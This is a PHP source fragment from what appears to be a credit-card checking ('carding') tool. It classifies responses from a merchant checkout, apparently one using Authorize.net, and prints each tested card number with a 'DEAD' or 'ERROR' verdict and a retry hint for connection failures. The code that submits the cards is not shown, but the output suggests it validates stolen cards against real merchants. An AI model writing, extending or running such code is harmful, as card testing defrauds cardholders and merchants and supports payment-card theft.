        foreach ($errorKeywords as $keyword) {
            if (stripos($message, $keyword) !== false) {
                $isSystemError = true;
                break;
            }
        }
        
        @unlink($cookies); // Clean up cookie file
        if ($isSystemError) {
            $out = "⚠️ 𝐄𝐑𝐑𝐎𝐑\n\n";
        } else {
            $out = "❌ 𝐃𝐄𝐀𝐃\n\n";
        }
        $out .= "*RESULT*\n";
        $out .= "𝐂𝐚𝐫𝐝: `$card`\n";
        $out .= "Amount: $$total\n";
        $out .= "𝐌𝐞𝐬𝐬𝐚𝐠𝐞: $message";
        return $out;
    }
    
    // Check if response indicates error
    if (isset($responseData['messages']) || isset($responseData['reload']) || isset($responseData['redirect'])) {
        @unlink($cookies);
        $out = "⚠️ 𝐄𝐑𝐑𝐎𝐑\n\n";
        $out .= "*RESULT*\n";
        $out .= "𝐂𝐚𝐫𝐝: `$card`\n";
        $out .= "Amount: $$total\n";
        $out .= "𝐌𝐞𝐬𝐬𝐚𝐠𝐞: " . ($message ?: "Checkout processing - check response file");
        return $out;
    }
    
    // Unknown response
    @unlink($cookies); // Clean up cookie file
    
    // Check for specific errors that need retry before returning
    $errorResult = detectAndConvertErrors($out ?? "Unknown error", $card);
    if ($errorResult) {
        return $errorResult;
    }
    
    $out = "⚠️ 𝐄𝐑𝐑𝐎𝐑\n\n";
    $out .= "*RESULT*\n";
    $out .= "𝐂𝐚𝐫𝐝: `$card`\n";
    $out .= "Amount: $$total\n";
    $out .= "𝐌𝐞𝐬𝐬𝐚𝐠𝐞: Unknown response (RETRY)";
    return $out;
    
}

/**
 * Detect specific error patterns and convert to retry message
 */
function detectAndConvertErrors($result, $card) {
    $errorPatterns = [
        '/Missing:.*nonce.*apiLoginID.*clientKey/i' => 'Missing payment credentials',
        '/cURL Error:.*TLS connect error/i' => 'Connection error',
        '/cURL Error:.*SSL routines.*unexpected eof/i' => 'SSL connection error',
        '/cURL Error:.*error:0A000126/i' => 'SSL protocol error',
        '/Site unreachable/i' => 'Site connection error',
    ];
    
    foreach ($errorPatterns as $pattern => $errorType) {
        if (preg_match($pattern, $result)) {
            return "⚠️ 𝐄𝐑𝐑𝐎𝐑\n\n*RESULT*\n𝐂𝐚𝐫𝐝: `$card`\n𝐌𝐞𝐬𝐬𝐚𝐠𝐞: {$errorType}. Please retry again.";
        }
    }
    
    return null;
}

?>